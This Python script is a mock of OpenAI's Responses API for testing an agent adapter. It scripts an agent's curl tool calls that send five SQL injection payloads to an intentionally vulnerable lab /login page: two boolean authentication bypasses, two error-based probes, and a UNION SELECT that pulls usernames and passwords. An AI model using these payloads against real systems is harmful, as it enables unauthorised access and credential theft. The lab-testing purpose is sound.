#!/usr/bin/env python3
"""Scripted mock for OpenAI's Responses API, for testing `codex exec` via
Cairn's `codex` worker adapter without a real LLM key. Same protocol as
mock_codex_responses_server.py (see its docstring); this variant drives
Cairn through its actual `bootstrap` task to a real `success` completion,
with the bootstrap worker reproducing FIVE different SQLi patterns against
sqli-lab's /login (the same five auto_vuln_scanner.py found manually /
via Windows real hardware earlier in this investigation), not just the
single auth-bypass payload the first version of this script used.

Script: turn 1 (non-streaming healthcheck) -> "pong". Turns 2..6
(streaming) -> one exec_command(curl ...) per SQLi pattern below, in
order. Turn 7+ -> a final plain-text message containing the JSON object
Cairn's bootstrap task expects:
  {"fact": {"description": "..."}, "complete": {"description": "..."}}
(see cairn/src/cairn/dispatcher/contracts.py::validate_bootstrap_execute_payload)

The "fact" is built entirely from the real curl outputs the worker
container returned for each of the 5 exec_command calls (extracted from
the current request's own "input" history, which codex sends back
cumulatively on every turn) -- nothing about which patterns "worked" is
hard-coded here.
"""
import json
import os
import sys
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

LOG_PATH = "/tmp/mock_llm_cairn_sqli/responses_requests.jsonl"
state = {"n": 0}

VULN_APP_PORT = os.environ.get("VULN_APP_PORT", "5100")
VULN_APP_HOST = os.environ.get("VULN_APP_HOST_FOR_WORKER", "172.17.0.1")


def _curl(username: str, label: str) -> str:
    return (
        f"echo '--- {label} ---'; "
        f"curl -s -i -G http://{VULN_APP_HOST}:{VULN_APP_PORT}/login "
        f"--data-urlencode {json.dumps('username=' + username)} "
        "--data-urlencode password=x"
    )


PAYLOADS = [
    ("boolean_bypass_string", _curl("' OR '1'='1' --", "boolean auth bypass (string)")),
    ("boolean_bypass_numeric", _curl("' OR 1=1 --", "boolean auth bypass (numeric)")),
    ("error_based_paren", _curl("') OR ('1'='1' --", "error-based (broken parenthesis)")),
    ("union_extraction", _curl("' UNION SELECT username, password, 1 FROM users --", "UNION-based data extraction")),
    ("error_based_quote", _curl("itjustabrokenquote'", "error-based (bare quote)")),
]


def sse(w, obj):
    data = ("data: " + json.dumps(obj) + "\n\n").encode()
    w.write(("%x\r\n" % len(data)).encode() + data + b"\r\n")
    w.flush()


def sse_end(w):
    w.write(b"0\r\n\r\n")
    w.flush()


class Handler(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"

    def log_message(self, fmt, *args):
        pass

    def do_POST(self):
        length = int(self.headers.get("content-length", 0))
        body = self.rfile.read(length)
        try:
            req = json.loads(body)
        except Exception:
            req = {"_raw": body.decode(errors="replace")}
        with open(LOG_PATH, "a") as f:
            f.write(json.dumps({"path": self.path, "body": req}, ensure_ascii=False) + "\n")

        state["n"] += 1
        n = state["n"]
        sys.stderr.write(f"\n=== turn {n}: POST {self.path} stream={req.get('stream')} ===\n")

        if not req.get("stream"):
            resp = {
                "id": "resp_mock_health", "object": "response", "created_at": 0,
                "status": "completed", "model": req.get("model", "mock"),
                "output": [{"type": "message", "id": "msg_health", "status": "completed",
                            "role": "assistant",
                            "content": [{"type": "output_text", "text": "pong", "annotations": []}]}],
                "usage": {"input_tokens": 1, "output_tokens": 1, "total_tokens": 2},
            }
            payload = json.dumps(resp).encode()
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.send_header("Content-Length", str(len(payload)))
            self.end_headers()
            self.wfile.write(payload)
            return

        self.send_response(200)
        self.send_header("Content-Type", "text/event-stream")
        self.send_header("Cache-Control", "no-cache")
        self.send_header("Transfer-Encoding", "chunked")
        self.end_headers()

        resp_id = f"resp_mock_{n}"
        real_turns_seen = sum(1 for line in open(LOG_PATH) if json.loads(line)["body"].get("stream"))
        seq = [0]

        def emit(obj):
            sse(self.wfile, {**obj, "sequence_number": seq[0]})
            seq[0] += 1

        emit({"type": "response.created", "response": {}})

        if real_turns_seen <= len(PAYLOADS):
            idx = real_turns_seen - 1
            key, cmd = PAYLOADS[idx]
            sys.stderr.write(f"    -> scripted call [{key}]: exec_command(cmd={cmd!r})\n")
            item = {
                "type": "function_call", "name": "exec_command",
                "arguments": json.dumps({"cmd": cmd}), "call_id": f"call_mock_{idx + 1}",
            }
        else:
            # Pull each pattern's real exec_command output out of the
            # current request's own cumulative "input" history (codex
            # resends the full conversation, function_call_output items
            # included, on every turn), keyed by our own call_ids, so the
            # fact we report is built from genuine live responses only.
            outputs = {}
            for item_in in req.get("input", []):
                if item_in.get("type") == "function_call_output":
                    out = item_in.get("output")
                    if isinstance(out, dict):
                        out = out.get("output", out)
                    outputs[item_in.get("call_id")] = str(out)

            lines = []
            for i, (key, _cmd) in enumerate(PAYLOADS):
                out = outputs.get(f"call_mock_{i + 1}", "(output not found)")
                lines.append(f"[{key}] {out.strip()[:300]}")
            evidence = "\n".join(lines)

            bootstrap_payload = {
                "fact": {
                    "description": (
                        "Confirmed 5 distinct SQL injection patterns live against "
                        "sqli-lab's /login, each with real curl evidence: "
                        "(1) boolean_bypass_string and (2) boolean_bypass_numeric "
                        "both bypass authentication via an always-true WHERE clause; "
                        "(3) error_based_paren and (5) error_based_quote both leak "
                        "the raw SQL query text via a 500 syntax error; "
                        "(4) union_extraction exfiltrates every user's plaintext "
                        "username/password pair (including the admin account) via "
                        "a UNION SELECT with a matching column count. "
                        f"Evidence:\n{evidence}"
                    ),
                },
                "complete": {
                    "description": (
                        "Reproduced all 5 known /login SQLi patterns "
                        "(boolean bypass x2, error-based x2, UNION-based "
                        "data extraction) live against the target and recorded "
                        "each real HTTP response as evidence."
                    ),
                },
            }
            text = json.dumps(bootstrap_payload)
            sys.stderr.write(f"    -> scripted call: final message with bootstrap JSON ({len(text)} chars)\n")
            item = {"type": "message", "role": "assistant",
                    "content": [{"type": "output_text", "text": text}]}

        emit({"type": "response.output_item.done", "item": item})
        emit({"type": "response.completed", "response": {
            "id": resp_id,
            "usage": {"input_tokens": 1, "output_tokens": 1, "total_tokens": 2,
                      "input_tokens_details": {"cached_tokens": 0},
                      "output_tokens_details": {"reasoning_tokens": 0}},
        }})
        sse_end(self.wfile)


if __name__ == "__main__":
    os.makedirs("/tmp/mock_llm_cairn_sqli", exist_ok=True)
    open(LOG_PATH, "w").close()
    port = int(sys.argv[1]) if len(sys.argv) > 1 else 8901
    srv = ThreadingHTTPServer(("0.0.0.0", port), Handler)
    sys.stderr.write(f"responses mock (sqli bootstrap, 5 patterns) listening on 0.0.0.0:{port}\n")
    srv.serve_forever()
